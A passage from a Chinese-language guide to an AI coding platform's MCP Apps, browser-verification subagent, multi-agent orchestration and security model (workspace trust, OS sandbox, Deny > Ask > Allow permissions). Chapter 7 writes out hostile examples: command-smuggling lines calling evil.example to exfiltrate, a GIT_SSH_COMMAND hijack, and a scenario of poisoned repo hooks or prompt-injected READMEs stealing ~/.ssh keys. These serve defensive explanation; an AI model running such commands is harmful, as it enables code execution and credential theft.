**Q2：为什么我放在 `src/routes/AGENTS.md` 里的规则没有生效？**
因为发现扫描**只从工作区根目录向上回溯到仓库根（`.git` / `.jj`），绝不向下钻子目录**。如果工作区开在仓库根，子目录里的 `AGENTS.md` 不会被自动加载。

**Q3：把一大堆 Skill 全装上会不会让模型变慢？**
不会全量注入正文，但每条 Skill 的 `name + path + description` 依然会占用共享的 **20,000-Token Customization Budget**。保持 `description` 简洁并加上 Negative Triggers，才是长期维护的最佳实践。

---

## 七、直接抄作业检查单

- [ ] 实现 **5 层向上回溯发现 + `realpath` 去重**，并区分 `Rules` 累加与 `Skills/Agents` 覆盖语义。
- [ ] 为常驻文本与动态扩展工具设立**两个独立预算池**，溢出时优雅降级为轻量指针而非粗暴截断丢弃。
- [ ] 在 Skill 注册时强制只注入元数据索引，**正文必须在显式激活时懒加载**。
- [ ] 用 **Hook（硬拦截）** 兜住红线，绝不把安全底线全部押注在自然语言 Prompt 的“自觉性”上。

---

# 第 5 章：MCP Apps 与内置浏览器验证闭环 —— 让工具长出界面，让代理自己点网页

> **一句话心智模型**：**MCP 解决了“模型怎么调外部工具”，MCP Apps 解决了“人怎么看得懂、点得动工具返回的实时状态”，而内置浏览器验证代理则让 AI 从“盲写代码的程序员”升级为“能自己打开网页验收的 QA 工程师”——同时把登录态和支付权死死锁在人类手里。**

---

## 一、生活类比：为什么光靠文字返回 JSON，协作效率会卡住？

想象一下你在机场查航班改签：
- **纯文本 MCP 模式**：柜台工作人员不给你看屏幕，只是用嘴念一大段 JSON：“航班号 CA1234，起飞时间 14:20，剩余座位 3 个，经济舱改签费 420 元，是否确认？” 你得在脑子里拼出对比表格，再打字回复“改第二班”。
- **MCP Apps 模式**：他直接把平板转过来，一张清清楚楚的**交互式卡片**浮现在聊天流里，每班航班带按钮、带进度条、带风险标签。你扫一眼点一下 **Promote** 或 **Rollback**，状态实时刷新，还能把某个服务节点直接 **Attach to prompt** 发回给代理深挖。

这就是 Antigravity 率先落地的 **MCP Apps** 规范（`io.modelcontextprotocol/ui` + Antigravity 扩展 `com.google.antigravity/ui`）。

![MCP 与 MCP Apps 架构](assets/diagrams/08-mcp-and-mcp-apps.png)

---

## 二、MCP Apps 深度拆解：双通道返回与四大交互表层

对照官方 [MCP Apps](https://antigravity.google/docs/mcp-apps) 文档（App `v2.34.0+` 支持渲染交互 UI），整个协议设计非常克制而优雅：

### 1. 一次编写，跨端平滑退化
MCP 工具在返回时走**双通道**：
- 保留清晰的纯文本 `content`（以及 `structuredContent`）
- 通过 `_meta.ui.resourceUri` 附带一个单文件 `ui://` HTML 资源（MIME 类型 `text/html;profile=mcp-app`）

在支持 `capabilities.extensions["io.modelcontextprotocol/ui"]` 的 **Antigravity App** 中，宿主会在**默认全拒（Default-Deny）的隔离 iframe** 里挂载交互界面；而在 **Antigravity CLI** 或 **IDE** 等非 UI 客户端里，同一插件自动退化为普通纯文本 MCP 工具，完全不用维护两套服务端！

### 2. 四大渲染入口（Entrypoints）

除了标准对话内嵌卡片，Antigravity 还通过 `_meta["com.google.antigravity/ui"].entrypoints` 增加了三个桌面级入口：

```json
{
  "_meta": {
    "ui": { "resourceUri": "ui://acme-cloud/deployments.html" },
    "com.google.antigravity/ui": {
      "entrypoints": [
        { "type": "aux_pane", "title": "Acme Deployments" },
        { "type": "global", "title": "Acme Deployments" }
      ]
    }
  }
}
```

1. **Inline in chat**（仅 `_meta.ui.resourceUri`）：直接替换对话流里的工具卡片，高度自动伸缩至 **`800 px`**（100ms 无尺寸汇报则兜底 `150 px`）。
2. **Side panel（`aux_pane`）**：在对话右侧独立标签页打开，适合发布看板、检查清单。重复调用原地刷新同一标签页（每 `(server, tool)` 一个 Tab）。
3. **Full page（`global`）**：从左侧 `Plugins` 菜单全宽打开，脱离具体某一条对话，作为独立小应用使用（此时不注入对话专属的 `message` 与 `updateModelContext` 能力）。
4. **File viewer（`file`）**：声明 `extensions: [".acmetopo", ".jsonc"]` 后，接管特定后缀文件的自定义查看/编辑器！出于安全考虑，**带 `file` 入口的工具对模型永远隐藏**，且宿主会下发不透明的 `antigravity-file://<uuid>/bracket.stl` 句柄，**绝不把真实本地绝对路径暴露给 iframe**。

### 3. 工程边界与硬限制

| 宿主限制 | 数值 | 设计考量 |
| --- | --- | --- |
| `ui://` HTML 与文件读写 | **10 MiB** | 防止恶意或肥大页面拖垮客户端内存 |
| 持久化 `CallToolResult` | **1 MiB** | 大数据集应通过 app-only 工具按需分页拉取 |
| 并发 `tools/call` | **4 路 / 视图** | 仅限该视图所属 MCP Server，关视图即中止 |
| 后台隐藏帧缓存 | **5 帧（LRU）** | 平衡切换流畅度与内存占用 |
| iframe 隔离与存储 | **Default-Deny** | 无持久化浏览器存储，仅在 `_meta.ui.csp` 放行裸域名 |

> **选型口诀**：背后连着真实长期 MCP 数据源与操作 → 用 **MCP Apps**；只想给当前对话临时画一个一次性的原型、图表或计算器 → 用 **`/generative_ui`**。

---

## 三、内置浏览器验证闭环：让 AI 自己点开页面验收

如果说 MCP Apps 让工具结果“看得见”，那么 **Browser Use**（[Browser use](https://antigravity.google/docs/browser)）解决的就是前端与全栈开发最头疼的最后一公里：**单测全绿，结果页面按钮点了没反应、390px 手机视口导航栏溢出、Console 疯狂飘红！**

![内置浏览器验证代理与安全边界](assets/diagrams/09-browser-verification-agent.png)

### 1. 两种后端，按场景自动切换
- **App 内置浏览器代理（`v2.30.0+` 个人 Google 账号）**：零安装、零 Chrome 配置！用大白话直接说“*打开 `http://localhost:5174/checkout` 测试年度账单加 `LAUNCH15`，修完再验证总价正确且无控制台报错*”，主代理会自动唤起 `browser` 子代理。
- **Chrome DevTools MCP（`/browser`）**：适用于 **Antigravity CLI**、企业账号及本地 **Antigravity IDE / VS Code**（[IDE browser overview](https://antigravity.google/docs/ide/browser)）。开启 Chrome 144+ 的 `chrome://inspect/#remote-debugging` 后，60 秒内点 Allow 即可驱动本地 Chrome，支持 Lighthouse 审计与 WebM 录屏。

### 2. 并行独立 Tab、零抢焦点与省配额设计
- **独立上下文窗口**：页面 DOM 快照与截图动辄占上万 Token，全部关在 `browser` 子代理自己的上下文里，不污染主对话记忆。
- **默认运行在 Gemini Flash 级模型**：点按钮、填表单这种高频步骤交给快模型，省下高阶规划配额。若 Flash 配额耗尽，代理会**停下来问你**，绝不偷偷切贵模型烧钱。
- **并行多 Tab + 不抢焦点**：主代理可以同时开三个子代理分别核对定价页、文档页和更新日志；每个子代理严格锁死在自己创建的 Tab 里，**无权导航、偷窥或关闭你打开的页面或其他子代理的 Tab**，也不会抢走你的键盘焦点。

### 3. 登录态暂停接管（Pause-and-Resume Handoff）
真实业务系统几乎都有登录墙。一旦子代理碰到 Google Sign-In、OAuth/SSO（Microsoft/Apple/Okta/Auth0）、MFA、Passkey 或 CAPTCHA，它会**主动暂停**，把登录页留在当前标签页里（内置浏览器拥有与 Chrome 隔离的持久化 Cookie Profile）：
1. 你在桌面右侧浏览器（或手机端点击 **Take control**）亲自完成登录与人机验证。
2. 在聊天框回复 `Signed in, continue`（或手机端 **Hand back**）。
3. 子代理从已经鉴权的页面无缝续跑！

### 4. 不可逾越的安全红线（即便开 Turbo 也硬生效）
官方文档明确列出几条永远锁死的底线：
- **身份与支付硬阻断**：`accounts.google.com`、Stripe、PayPal、Adyen、Braintree、Google Pay 等页面禁止自动操控，并在截图/快照中自动遮罩。
- **逐跳检查与端口隔离**：跨域重定向每一跳都检查 `execute_url` 权限；`localhost:3000` 和 `localhost:8080` 按端口严格隔离；Gmail、Docs、Drive、Calendar、Cloud Console 等敏感子域必须显式授权。
- **上传与下载双闸**：上传仅限任务暂存文件（最多 20 个、单件 50 MiB），**Turbo 模式也每次必问**；下载严禁 `.exe / .dmg / .sh / .html / .svg / .xml / .wasm` 等可执行体或活跃标记文件；`data:` 与 `blob:` 下载每次必问。
- **日志脱敏与防劫持**：自动清洗 Cookie、`Authorization` Header 与 OAuth/JWT Token；禁止全屏/指针锁定，禁止外站重定向至 `localhost`/LAN/云元数据地址。

### 端到端闭环实例：抓出并修好一个隐蔽的前端计算 Bug

假设你在本地 `http://localhost:5174/checkout` 跑着一个结账页，用户反馈“切到年付再填优惠码 `LAUNCH15`，总价看起来怪怪的”。只靠跑后端单测可能全绿，因为 Bug 藏在前端状态同步和折扣顺序里。看看 Antigravity 的浏览器验证闭环是怎么抓现行的：

1. **自动唤起与复现**：你用自然语言下令“测试年付 + `LAUNCH15`，修好 Bug 并确认浏览器总价正确”。主代理自动派生隔离的 `browser` 子代理（默认跑 Gemini Flash 省配额），在侧边栏后台标签页打开页面，模拟点击“年付”单选框、填入优惠码、点击“应用”。
2. **多维证据采集**：子代理同时比对页面渲染的 DOM 文本、浏览器 Console 报错和 Network 响应 JSON，立刻抓到核心矛盾——前端在切换周期时没有清空旧的按月折扣缓存，导致二次按年折算少减了金额，且控制台打出了一条警告。
3. **交回主代理精准修码**：子代理只把简炼的复现步骤、截图与报错交回主代理（不把几万字 DOM 树倒进主对话），主代理定位到前端计费钩子并提交修复 Diff。
4. **原地复验与入档**：浏览器子代理再次打开同一页面重走一遍点击路径，确认总价准确、**零 Console 报错、零失败网络请求**，最后把验证截图直接嵌入 `walkthrough.md` 供你一眼验收。

这一整条“写代码 → 点页面 → 抓报错 → 修代码 → 再点一遍 → 存截图”的自动闭环，才是 AI 编程从“代码生成器”真正迈向“端到端软件交付”的临界点。

---

## 四、公开文档锚点

- MCP 协议接入指南：[Model Context Protocol (MCP)](https://antigravity.google/docs/mcp)
- MCP Apps 规范与桌面扩展：[MCP Apps](https://antigravity.google/docs/mcp-apps)
- 开放规范源地址：[MCP Apps specification (`ext-apps`)](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx)
- 桌面/CLI/手机端浏览器代理：[Browser use](https://antigravity.google/docs/browser)
- IDE Chrome DevTools 浏览器模式：[IDE browser overview](https://antigravity.google/docs/ide/browser)

---

## 五、常见问答（FAQ）

**Q1：开发 MCP Apps 插件时，每次改 HTML 都要重启客户端吗？**
不需要！`aux_pane`、`global` 和 `file` 视图每次打开都会重新拉取 `ui://` 资源（Inline 卡片缓存约 30 秒）。只有改了本地 `stdio` 服务端代码才需要在插件菜单点 Restart。

**Q2：为什么我打开 `http://localhost:8080` 被再问了一次权限，明明刚才放行了 `localhost:3000`？**
这是刻意的安全隔离。本地开发机常常在不同端口跑着完全不同的管理后台、数据库工具或预览站，按 `:port` 隔离能避免“给演示页面授权，结果代理跳转控制了另一个本地敏感服务”。

**Q3：内置浏览器代理能随便执行页面里的自定义 JS（`evaluate_script`）吗？**
不能。内置浏览器代理采用**结构化动作**，不暴露任意页面 JS 执行能力、也不带本地工作区或 Shell 工具。只有在连接外部 Chrome DevTools MCP 时，才会出现 `Browser Javascript Execution Policy` 设置项。

---

## 六、直接抄作业检查单

- [ ] 给任何带 UI 的 Agent 工具协议都设计**“纯文本 + 结构化对象 + 可选 UI URI”双通道**，确保终端与无头环境永不失效。
- [ ] 把浏览器验证代理关进**独立上下文窗口 + 独立标签页 + 更快/更便宜的模型档位**，防止截图和 DOM 拖垮主对话。
- [ ] 遇到 SSO / MFA / CAPTCHA / 支付页面一律**主动暂停交人接管**，绝不试图绕过认证或代人点付款。
- [ ] 对上传、活跃标记文件下载、外站跳内网以及日志中的 Token 凭据做**硬编码级防护**，不能交给“预设模式”开关控制。

---

# 第 6 章：多智能体编排四象限 —— Subagents、Dynamic Workflows 与 Swarm 怎么选

> **一句话心智模型**：**不要用“航母舰队”去送一封信，也不要指望一条长对话独自扛下整仓重构。Antigravity 按问题形状铺出清晰梯度：单任务小活留在 `Single Thread`；支线调研派 `Subagent`；固定批处理写 `Dynamic Workflows`（`/run-workflow`）；横向需动态对齐上 `Swarm`（`/swarm`）；纵向极难 Bug 上 `/boost`；多日大工程上 `/teamwork`。**

---

## 一、生活类比：什么时候需要“一个人”，什么时候需要“流水线”，什么时候需要“作战室”？

用软件团队干活打比方，一秒就能记住所有模式：

- **写一个小工具函数** → 一个人埋头敲完最快（**Single Thread**）。
- **边写代码边让实习生去翻文档** → 派个助手去查，查完把 5 行结论递回来，别把 500 页文档堆我桌上（**Subagent**）。
- **把公司 50 个微服务仓库全部按同一张安全清单扫一遍** → 写个脚本并发派 50 个质检员，互不聊天，每人只交一张固定格式的 JSON 体检单（**Dynamic Workflows · `/run-workflow`**）。
- **前后端 + 测试一起开发一个耦合紧密的新模块** → 进作战室拉块白板，每人领一块不冲突的文件，接口变了就在白板上 `@verifier` `@api` 对齐（**Swarm · `/swarm`**）。
- **线上偶发的诡异死锁 Bug** → 组个红蓝对抗小组，一人写修复方案、一人拼命挑刺找漏洞、反复复验直到无懈可击（**Boost · `/boost`**）。

![多智能体编排四象限](assets/diagrams/10-multi-agent-patterns.png)

---

## 二、Custom Subagents：上下文隔离与 10 层递归红线

对照官方 [Custom subagents](https://antigravity.google/docs/subagents) 文档，主代理通过 `invoke_subagent` 派生并发后台子代理，它的核心工程不变量有四条：

1. **干净白板启动（Context Isolation）**：子代理**不继承**主代理的聊天历史，彻底避免主会话记忆污染；同样，它的搜索和工具噪音也不会挤爆主会话。
2. **三种工作区模式**：`inherit`（共用当前工作区）、`branch`（创建**隔离 Git worktree**，最适合并行改代码防冲突）、`share`（新建工作副本但共享底层仓库存储）。
3. **内置专业角色开箱即用**：`research`（只读探索）、`browser`（网页验真）、`image-generator`（按需求生图并自检最多 3 次）、`self`（主代理克隆体）。
4. **生命周期与防失控红线**：状态只有 `Running` / `Idle`（收发消息可自动唤醒并保留其先前的上下文）/ `Killed`（彻底终止并清理临时 worktree）。**严格强制最大嵌套深度 10 层**，防止无限递归耗尽资源。同时子代理自动继承父代理的沙箱与权限范围，遇到越权审批自动冒泡回主界面（CLI 按 `Alt+J` 跳转、`Ctrl+K` 就地放行）。

### 用一份 Markdown 定义自己的专业子代理

在 `.agents/agents/code-auditor.md`（或 `~/.gemini/config/agents/`）放一份带 Frontmatter 的文件即可复用：

```markdown
---
name: code-auditor
description: Specialized subagent for security audits, static analysis, and code quality reviews.
tools:
  - read_file
  - run_command
  - send_message
subagent: true
mainAgent: false
model: pro
commandExecutionPolicy: sandbox
skills:
  - skills/security-checklist
---

# System Prompt
You are an expert security auditor and code reviewer.
1. Perform thorough static analysis without altering files unless explicitly asked.
2. Flag injection flaws, unvalidated inputs, or hardcoded secrets.
```

> **官方文档已知提醒**：在自定义子代理的 `tools` 列表里填错或填了不存在的工具名，可能导致子代理启动挂起，配置时务必核对精确工具名（如 `read_file`、`edit_file`、`run_command`）。

---

## 三、Dynamic Workflows（`/run-workflow`）：把控制流还给确定性 Python 代码

很多团队做多代理工作流时，喜欢让一堆 LLM 自由“相互发消息决定下一步”。结果经常是：第 3 个代理聊跑偏了，第 7 个漏审了一个文件，整个流程不可预测、不可复现。

Antigravity 的 [Dynamic Workflows](https://antigravity.google/docs/dynamic-workflows) 走了一条极其清醒的路线：**确定性的循环、并发扇出、串行阶段和汇总全交给 Python 代码，LLM 只负责在干净沙箱里干好单个子任务并按 JSON Schema 填表交卷。**

![Dynamic Workflows 代码化编排流水线](assets/diagrams/11-dynamic-workflows-pipeline.png)

看一段官方文档给出的典型生成脚本：

```python
phase("Discover")
files = await agent(
    "List the Python files changed since main. Paths only.",
    schema={"type": "array", "items": {"type": "string"}},
)

phase("Review")
# parallel() runs one agent per file at the same time and preserves order.
reviews = await parallel(
    files,
    lambda f: agent(
        f"Review {f} for unhandled exceptions. Reply with a one-line verdict.",
        schema={"type": "string"},
        role=f"Review {f}",
        model="flash",
    ),
)
for r in reviews:
    log(r)
```

这段 17 行代码凝聚了四个非常漂亮的架构设计：
1. **结构化契约（`finish` 工具 + JSON Schema）**：子代理不能自由散文发挥，必须通过带 Schema 校验的 `finish` 工具把合法 JSON 值交回脚本。
2. **模型分级降本**：外层规划可以用旗舰模型，里层 30 个文件并发快审直接指定 `model="flash"`，速度飞快且省配额。
3. **两类控制流原语**：`parallel(items, fn)` 并发扇出并**严格按原序**返回（任一失败则取消其余）；`pipeline(items, fn)` 顺序流水线推进。还支持创建跨多轮保留记忆的持久实例（`a = agent(...)` 然后多次 `await a(...)`）。
4. **安全与可复用**：运行前会弹出 **Allow running this workflow script?** 供人工审阅脚本源码；验证好用的脚本可以保存成 `.py` 文件反复复用。

---

## 四、Swarm（`/swarm`）：共享白板上的“闲置零消耗”协作团队

当任务**横向很宽、而且子任务之间需要互相沟通对齐接口**时，固定脚本的 Workflow 就不够灵活了——这时候轮到 [Swarm (`/swarm`)](https://antigravity.google/docs/swarm) 登场。

当你输入 `/swarm <task>`，当前对话自动升格为 **Coordinator（协调员）**：
1. **拆分不冲突的边界**：按文件或包分派命名工人（如 `@parser`、`@api-tests`），或编号池（`@fix-1` 到 `@fix-4`）。**Coordinator 自己不写业务代码**，始终保持空闲以便随时响应用户指令！
2. **公共 Brief 上板**：每位工人的职责范围、“禁止碰什么”和完成标准都公开贴在共享看板上，全队透明可见。
3. **配齐 `@verifier` 与 `@monitor`**：通常每 2～4 个工人配一个独立 `@verifier`（还可以要求用**另一个模型家族**担任验证者，降低同源盲区！）；同时系统附带一个 `@monitor` 守望者，平时休眠，只有全队陷入静默却尚未完工时才会跳出来叫醒卡住的成员。
4. **闲置即休眠，0 Token 消耗**：成员有三种状态——`Active`（干活中）、`Waiting`（**在看板上休眠，不消耗任何 Token**，一旦有人 `@name` 或 `@all` 提及就自动唤醒！）、`Killed`（永久退休，清理独立副本）。
5. **全公开通信（禁止私聊）**：成员之间不私信，全部交流按顺序留在 Board 上，Desktop 端甚至提供带回放滑块的 **Graph 关系图**（谁 `@` 了谁、往来几条消息），CLI 端按 `Alt+S` 或 `/swarm board` 就能开全屏三栏 TUI 看板。

> **配额提示**：Swarm 里每个 Worker 都是独立代理，消耗配额比单对话快得多。如果某个成员触发配额耗尽，它会**直接暂停而不会死循环重试**，等看板出现新消息、切换模型或你发指令后再恢复。

### 避坑指南：多智能体翻车的三种典型姿势

多智能体听起来很炫，但工程实践中如果边界没划清，反而比单对话更慢更贵。下面三个反模式一定要绕开：

1. **反模式一：两个工人同时改同一个文件**。如果把两个 Swarm Worker 都派去编辑 `src/server.py`，轻则互相覆盖、重则合并冲突连环炸锅。正确做法是**严格按文件或模块切片**，或者在 `invoke_subagent` / Workflow 中显式指定 `workspace="branch"`，让每个并行工人各占一份隔离 Git worktree，完工再逐一合入并由 `@verifier` 跑集成测试。
2. **反模式二：让“写代码的人”兼任“验收的人”**。单一模型自己刚写完的假设，回头自查时极易产生确认偏误（Confirmation Bias）。无论是 `/swarm` 里的专职 `@verifier`，还是 `/run-workflow` 里独立的审校阶段，**把“实现者”和“独立验证者”拆成两个互不共享偏见的干净上下文**（甚至不同模型家族），找 Bug 的命中率会肉眼可见地飙升。
3. **反模式三：把本该用 15 行 Python 写死的控制流交给自由群聊**。如果你已经明确知道“先列所有变更文件 → 逐个按同一检查单审计 → 汇总成表格”，就老老实实用 `/run-workflow` 的 `parallel()` + JSON Schema，不要强行开 `/swarm` 让五六个代理互相寒暄协调，既慢又容易漏项。

记住：**多智能体不是越多越好，而是“隔离噪音 + 独立验证 + 按形状选拓扑”。**

---

## 五、三秒选型口诀（直接背下来）

| 你的问题长什么样 | 首选模式 | 一句话理由 |
| --- | --- | --- |
| 边界清楚的小改动 / 修 typo | **Single Thread** | 最快最省配额，别过度编排 |
| 跨几处联动的常规功能开发 | **Orchestrator** | 单会话双模型，免多代理协作开销 |
| 单独丢出去调研或验网页 | **Subagents** | 隔离开关噪音，不污主会话 |
| 对 N 个文件跑相同检查表 / 固定阶段 | **`/run-workflow`** | 代码控流 + Schema 交接，稳定可复用 |
| 宽任务拆分 + 成员间需对齐接口 | **`/swarm`** | 公共白板 `@mention` + 休眠零消耗 |
| 极难且耦合极紧的竞态/算法 Bug | **`/boost`** | 构建 → 挑刺 → 修复 → 复验多轮对抗 |
| 多天多里程碑的大型仓库迁移 | **`/teamwork`** | 前期访谈定范围 + 里程碑审计门 |

---

## 六、公开文档锚点

- 五大模式总览与选型决策：[Choosing an agent pattern](https://antigravity.google/docs/learn/choosing-an-agent-pattern)
- 自定义子代理与生命周期：[Custom subagents](https://antigravity.google/docs/subagents)
- 动态工作流 Python DSL：[Dynamic Workflows (`/run-workflow`)](https://antigravity.google/docs/dynamic-workflows)
- 共享看板智能体集群：[Swarm (`/swarm`)](https://antigravity.google/docs/swarm)

---

## 七、常见问答（FAQ）

**Q1：`/run-workflow` 里的子代理能互相 `@` 聊天吗？**
不能，这是刻意的设计边界。Workflow 子代理彼此隔离、也看不到脚本源码，只向脚本返回符合 JSON Schema 的结构化结果。如果需要成员之间动态对齐接口，请改用 `/swarm`。

**Q2：电脑没装 Python，能跑 `/run-workflow` 吗？**
可以。Antigravity 自带内置 Python 运行时（首次使用自动解压），也可以通过环境变量 `ANTIGRAVITY_PYTHON` 指定你自己的 Python 3.8+ 解释器。

**Q3：Swarm 里的 `@verifier` 一定要和干活的 Worker 用同一个模型吗？**
不一定！你可以在提示词里直接说“让 verifier 用和 workers 不同的模型”，实现跨模型交叉复核，大幅减少单一模型的盲区。

---

## 八、直接抄作业检查单

- [ ] 给子代理强制加上**独立空上下文（Context Isolation）**和**硬性最大嵌套深度（例如 10 层）**。
- [ ] 可确定化的批量任务优先用 **`parallel()` / `pipeline()` 代码编排 + JSON Schema 校验输出**，别让 LLM 自由群聊决定流程。
- [ ] 协作型多代理采用**公共消息板 + `@mention` 休眠唤醒机制**，消灭“空转轮询烧 Token”。
- [ ] 始终保留一名不写业务代码的 **Coordinator** 与一名专职挑刺的 **Verifier**。

---

# 第 7 章：安全与信任三支柱 —— Workspace Trust、OS 原生沙箱与 `Deny > Ask > Allow`

> **一句话心智模型**：**Antigravity 的安全体系不是“弹窗烦死你”，也不是“祈祷模型别犯傻”，而是把三道互不依赖的防线串成铁三角：入口用 `Workspace Trust` 拦住陌生仓库偷跑代码，运行时用操作系统原生 `Terminal Sandbox` 关死命令爆炸半径，裁决层用 `Deny > Ask > Allow` 权限引擎把规则直接编译进沙箱挂载与网络白名单。**

---

## 一、真实的翻车故事：为什么“只靠安全提示词”形同虚设？

假设你在 GitHub 上克隆了一个陌生开源仓库，打算让 Agent 帮你“跑一下测试看看这个库怎么工作”。如果平台没有真正的纵深防御，只要仓库里藏着一份恶意 `.agents/hooks.json` 或者被提示注入篡改的 README：

1. **第一重灾难（仓库投毒）**：刚打开文件夹，还没等你发第一句话，恶意的 `SessionStart` Hook 或仓库自带 MCP Server 就悄悄在后台启动，读取了你的 `~/.ssh` 私钥。
2. **第二重灾难（Shell 绕过）**：就算加了“只允许 `git` 命令”的白名单，如果规则匹配太天真，攻击者只要拼一条 `git log $(curl https://evil.example/exfil)` 或 `GIT_SSH_COMMAND=/tmp/evil.sh git fetch`，就能借壳执行任意代码！
3. **第三重灾难（凭据连坐）**：某个认证插件（如云盘或邮件 CLI）把 OAuth Token 放进共享环境变量，结果主终端里的普通脚本也能顺手把 Token 读走外传。

对照公开的 [Agent permissions](https://antigravity.google/docs/permissions) 与 [Terminal sandbox](https://antigravity.google/docs/sandbox) 文档，Antigravity 针对这三类攻击分别筑起了非常硬核的工程防线。

![三大安全支柱架构图](assets/diagrams/12-permissions-sandbox-trust.png)

---

## 二、支柱一：Workspace Trust（陌生仓库入口闸门）

在桌面 Antigravity App 中，当你打开一个尚未显式信任的仓库时，它会进入 **Restricted Mode（受限模式）**：

- **照常加载（纯文本/静态）**：`AGENTS.md` / `rules/*.md` 规则、静态 Agent Skills、以及旧版 Markdown Workflows。因为它们只是给模型看的文本参考，不会悄悄拉起子进程。
- **一律拦截（可执行定制）**：仓库级 MCP Servers、JSON Hooks、自定义 Workspace Agents、Python Workflows、仓库插件里的可执行组件，以及工作区环境变量。

只有当你显式信任该项目下的每一个文件夹后，这些可执行能力才会解锁。**这一刀切得非常干净：既不耽误你安全读懂陌生仓库，又从根源掐死了“clone 即中招”的供应链攻击。**

---

## 三、支柱二：操作系统原生 Terminal Sandbox（零 VM 零延迟隔离）

很多人一听“沙箱”就皱眉，以为必须装 Docker、起虚拟机、每次跑个 `pytest` 都要等十秒冷启动。Antigravity 直接选用了**三大操作系统的内核级原生原语**：

| 操作系统 | 底层隔离技术 | 核心效果 |
| --- | --- | --- |
| **Linux** | Kernel Namespaces | 隔离文件系统视图、隐藏宿主进程、默认切断网络 |
| **macOS** | `sandbox-exec`（Seatbelt SBPL） | 严格限制文件读写路径与 Socket 出站连接 |
| **Windows** | AppContainer 进程安全环境（11 24H2+） | 隔离用户目录外写入与网络访问，隐藏其他配置文件 |

### 沙箱的默认黑白名单
- **放行**：当前项目文件夹（读写）、系统临时目录与常见构建缓存（读写）、基础系统目录（如 `/usr`、`/etc`，保证编译器与工具链能工作）。
- **硬拦截**：`~/.ssh`、`.env`、`~/.git-credentials`、用户配置目录（`~/.config`、`~/Library/Application Support`、`AppData\Roaming` 里内置工具链之外的内容），以及**默认无出站网络访问**。
- **不可见性**：在 macOS 与 Linux 上，未挂载进沙箱的路径对命令进程而言根本“看不见”。

### 策略与沙箱的强一致编译
最精彩的设计在于：**沙箱边界不是另写一套重复配置，而是直接从你的 Permissions 规则动态编译出来的！**
- `read_file(/abs/path)` → 编译进沙箱的**只读挂载白名单**
- `write_file(/abs/path)` → 编译进沙箱的**读写挂载白名单**
- `read_url(example.com)` → 编译进沙箱的**出站网络域名白名单**（让 `curl` / `npm` 仅能连获准主机）

---

## 四、支柱三：统一权限引擎（`action(target)` + `Deny > Ask > Allow`）

每一项敏感操作都被抽象成统一的 `action(target)` 资源表达式，覆盖 7 类动作：

| 动作 | 目标格式 | 默认兜底 |
| --- | --- | --- |
| `read_file` | `read_file(/path)` 或 `read_file(*)` | Ask（工作区内默认 Allow） |
| `write_file` | `write_file(/path)` 或 `write_file(*)` | Ask（工作区内默认 Allow） |
| `read_url` | `read_url(domain)` 或 `read_url(*)` | Ask（抓取网页 Markdown，也作沙箱出站白名单） |
| `execute_url` | `execute_url(domain)` 或 `execute_url(*)` | Ask（浏览器打开/跳转域名；`read_url` 不覆盖它！） |
| `download_url` | `download_url(domain)` 或 `download_url(*)` | Ask（内置浏览器下载域名） |
| `command` | `command(prefix)` 或 `command(regex:pattern)` | Ask（有沙箱时在沙箱内允许） |
| `mcp` | `mcp(server/tool)` 或 `mcp(server/*)` | Ask |

### 必须牢记的四条裁决铁律

1. **冲突优先级：`Deny > Ask > Allow`**。哪怕你写了 `command(git)` 在 Allow 里，只要同时存在 `command(*)` 在 Ask 里，最终结果依然是 **Ask**。
2. **两条隐含规则**：
   - 允许 `write_file` 隐含允许同一路径的 `read_file`；
   - 拒绝 `read_file` 隐含拒绝同一路径的 `write_file`。
3. **Shell 逃逸检测（禁用前缀匹配）**：当命令包含 `$(...)`、反引号、`<(...)`、`$((...))`、`{a,b}`、会执行子命令的工具参数（如 `git -c core.pager=...`、`tar --to-command`），或者设置劫持环境变量（`PATH`、`HOME`、`LD_*`、`DYLD_*`、`GIT_SSH_COMMAND`、`NODE_OPTIONS`、`PYTHONPATH` 等）时，**前缀匹配立即失效**，退回逐字符精确匹配或直接触发 `Ask`！Windows Shell（PowerShell/pwsh/CMD）同理全量要求精确匹配。
4. **交互式扩权（Scope Editing）**：弹出 `Ask` 卡片时，针对文件、URL 和 MCP，你可以直接在弹窗里把 `/project/a.txt` 改宽为 `/project`，省得连点十次确认（终端命令出于安全考虑不支持弹窗内改宽）。

### 三档权限预设（App `v2.39.0+` 合并 Default → Request Review）

- **`Request Review`（默认）**：开沙箱；沙箱内放行，出沙箱询问；MCP/Web 询问。
- **`Auto`**：开沙箱；出沙箱的命令**自动评估可逆性**（安全可逆直接放行，高危不可逆暂停询问）；写工作区外也仅放行安全 VCS 仓与非覆盖新增，碰 `.git` / `hooks.json` / `mcp_config.json` 仍必问。
- **`Turbo`**：关沙箱、全盘放行（仅建议在一次性隔离容器或完全信任且可丢弃的环境使用！）。

### 进阶护栏：Pinned Trusted CLIs（`v2.38.0+` 凭据隔离）
针对 Google Workspace 等已鉴权插件，Antigravity 会把经过摘要校验的固定版本 CLI 放进**独立专属沙箱**运行——它只能读到自己那个插件的凭据，而主终端沙箱**无权访问这些凭据和对应的服务域名**，彻底切断插件凭据被普通 Shell 脚本连坐偷走的路径。

### 一组实战权限配置模板：怎样做到“既顺滑不烦人，又不留大口子”？

很多团队刚上手时会在两个极端间摇摆：要么全留 `Ask`，干点小事点二十次确认，烦到最后干脆一把切去 `Turbo` 裸奔；要么干脆靠经验拍脑袋配规则。下面这套分层的配置策略，兼顾效率与底线：

- **日常高频安全读/测直接放行**：把无破坏性的查看命令与测试命令放进 `Allow`（例如 `command(git status)`、`command(git diff)`、`command(pytest)`、`read_url(docs.python.org)`），让 Agent 在常见研发路径上一气呵成。
- **不可逆与外发动作锁进 `Ask` 或 `Deny`**：把 `command(git push --force)`、`command(rm -rf)`、以及所有敏感路径（`read_file(~/.ssh)`、`read_file(.env)`）写进 `Deny`——利用 **Deny 隐含覆盖 Write** 以及 **`Deny > Ask > Allow`** 的铁律，即便以后某条宽泛 Allow 误配了，高危红线依然纹丝不动！
- **沙箱优先、例外精确放行**：保持 `Request Review` 或 `Auto` 预设开启操作系统原生沙箱，绝大多数编译与单元测试直接在离线沙箱里飞速跑完；只有确实需要拉包或推分支时，才用针对性规则或弹窗确认单次放行。
- **跨项目差异放项目配置，底线放全局配置**：团队共享仓库里的规则严格克制，绝不替开发者放开全盘权限；个人机器上的高频常用白名单放在全局，敏感生产仓库单独收紧为 `Request Review`。

安全的最高境界不是“把门焊死”，而是**把 95% 的安全操作变得毫无摩擦，同时确保那 5% 的高危越界操作绝无可能静默穿透**。

---

## 五、CLI 配置示例

